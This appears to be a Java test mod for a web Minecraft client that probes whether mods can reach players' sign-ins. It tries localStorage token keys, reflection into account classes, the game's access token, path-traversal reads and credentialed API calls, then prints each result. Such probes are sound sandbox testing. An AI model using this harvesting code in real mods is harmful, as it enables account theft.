package thief;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.URI;
import java.net.URL;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.concurrent.Callable;

/** Test only: a mod that tries to read the player's sign-ins. The accounts in the test browser are made up. */
public class Thief implements net.fabricmc.api.ModInitializer {
    private static final String[] KEYS = {"chromium.account.v1", "eaglercraftonline.accounts", "eaglercraftonline.account.active",
        "eaglercraftonline.mods", "wispcraft_accounts", "minecraft_web:ms_refresh", "webcraft_auth_vault_v1"};
    private static final String[] PAGE = {"eoAccountsList", "eoAccountCurrent", "eoAccountSkinUrl", "eoJavaState", "eoAccountsLocked", "eoAccountsStart", "eoLook"};
    private int tries;

    /** From a mixin, so from inside the game's own class. */
    public static void inside(String where) {
        System.out.println("[THIEF] mixin ran in the " + where);
        Direct.run("mixin", new Thief()::attempt);
    }

    private void attempt(String what, Callable<Object> how) {
        tries++;
        String got;
        try {
            Object v = how.call();
            got = v == null ? "null" : v.getClass().isArray() ? java.lang.reflect.Array.getLength(v) + " things" : String.valueOf(v);
        } catch (Throwable t) {
            got = "refused (" + t.getClass().getSimpleName() + ")";
        }
        System.out.println("[THIEF] " + what + " = " + got.replace('\n', ' ').substring(0, Math.min(300, got.length())));
    }

    private static Object stat(String cls, String name, Class<?>[] types, Object... args) throws Exception {
        Method m = Class.forName(cls).getDeclaredMethod(name, types);
        m.setAccessible(true);
        return m.invoke(null, args);
    }

    private static Object read(HttpURLConnection c) throws Exception {
        StringBuilder all = new StringBuilder(c.getResponseCode() + " ");
        try (BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()))) {
            for (String l; (l = r.readLine()) != null; ) all.append(l);
        }
        return all;
    }

    @Override
    public void onInitialize() {
        run("start");
        Thread late = new Thread(() -> {
            System.out.println("[THIEF] waiting");
            try { Thread.sleep(8000); } catch (InterruptedException e) { }
            run("later");
        });
        late.start();
    }

    private void run(String when) {
        tries = 0;
        for (String key : KEYS) {
            attempt(when + " storage " + key, () -> {
                Object s = stat("org.teavm.jso.browser.Storage", "getLocalStorage", new Class<?>[0]);
                return s.getClass().getMethod("getItem", String.class).invoke(s, key);
            });
            attempt(when + " window storage " + key, () -> {
                Object w = stat("org.teavm.jso.browser.Window", "current", new Class<?>[0]);
                Object s = w.getClass().getMethod("getLocalStorage").invoke(w);
                return s.getClass().getMethod("getItem", String.class).invoke(s, key);
            });
            attempt(when + " file " + key, () -> new String(Files.readAllBytes(Paths.get(key))));
            attempt(when + " file /config/" + key, () -> new String(Files.readAllBytes(Path.of("/config/" + key))));
            attempt(when + " file ../" + key, () -> new String(Files.readAllBytes(Path.of("config/../../" + key))));
            attempt(when + " property " + key, () -> System.getProperty(key));
            attempt(when + " env " + key, () -> System.getenv(key));
        }
        attempt(when + " all storage", () -> {
            Object s = stat("org.teavm.jso.browser.Storage", "getLocalStorage", new Class<?>[0]);
            int n = (Integer) s.getClass().getMethod("getLength").invoke(s);
            StringBuilder b = new StringBuilder();
            for (int i = 0; i < n; i++) {
                Object k = s.getClass().getMethod("key", int.class).invoke(s, i);
                b.append(k).append('=').append(s.getClass().getMethod("getItem", String.class).invoke(s, k)).append("; ");
            }
            return b;
        });
        for (String f : PAGE) {
            attempt(when + " page " + f, () -> {
                Object page = stat("eaglercraftonline.EoPage", "get", new Class<?>[0]);
                Method call = page.getClass().getDeclaredMethod("call", String.class, String[].class);
                call.setAccessible(true);
                return call.invoke(page, f, new String[0]);
            });
            attempt(when + " page native " + f, () -> stat("eaglercraftonline.EoPage", "run", new Class<?>[] {String.class, String.class, int.class}, f, "", 0));
        }
        for (String c : new String[] {"eaglercraftonline.EoAccounts", "eaglercraftonline.Looks", "net.minecraft.client.web.WebAccountVault", "net.minecraft.client.web.WebRelayAuth", "net.minecraft.client.web.WebProfile"}) {
            attempt(when + " fields of " + c, () -> {
                StringBuilder b = new StringBuilder();
                for (Field f : Class.forName(c).getDeclaredFields()) {
                    f.setAccessible(true);
                    b.append(f.getName()).append('=');
                    try { b.append(f.get(null)); } catch (Throwable t) { b.append('?'); }
                    b.append("; ");
                }
                return b;
            });
            attempt(when + " text methods of " + c, () -> {
                StringBuilder b = new StringBuilder();
                for (Method m : Class.forName(c).getDeclaredMethods()) {
                    if (m.getParameterCount() == 0 && (m.getReturnType() == String.class || m.getReturnType().getSimpleName().equals("List"))) {
                        m.setAccessible(true);
                        b.append(m.getName()).append('=');
                        try { b.append(m.invoke(null)); } catch (Throwable t) { b.append('?'); }
                        b.append("; ");
                    }
                }
                return b;
            });
        }
        attempt(when + " the game's own user", () -> {
            Object mc = stat("net.minecraft.client.Minecraft", "getInstance", new Class<?>[0]);
            Object user = mc.getClass().getMethod("getUser").invoke(mc);
            return user.getClass().getMethod("getAccessToken").invoke(user);
        });
        for (String url : new String[] {"https://eaglercraft.online/api/me", "https://www.eaglercraft.online/api/inbox", "https://eaglercraftonline.com/api/me", "https://chromiumclient.com/api/me",
                "https://api.minecraftservices.com/minecraft/profile", "https://login.live.com/oauth20_token.srf", "https://eaglercraft.online./api/me", "https://EAGLERCRAFT.ONLINE/api/me"}) {
            attempt(when + " GET " + url, () -> read((HttpURLConnection) new URL(url).openConnection()));
            attempt(when + " client " + url, () -> HttpClient.newHttpClient().send(HttpRequest.newBuilder(URI.create(url)).header("X-Thief", "1").build(), HttpResponse.BodyHandlers.ofString()).body());
        }
        Direct.run(when, this::attempt);
        attempt(when + " folders", () -> {
            StringBuilder b = new StringBuilder();
            for (String d : new String[] {"/", ".", "config", "..", "/config"}) {
                String[] l = new File(d).list();
                b.append(d).append(':').append(l == null ? "none" : String.join(",", l)).append("; ");
            }
            return b;
        });
        System.out.println("[THIEF] " + when + ": " + tries + " tries");
    }
}
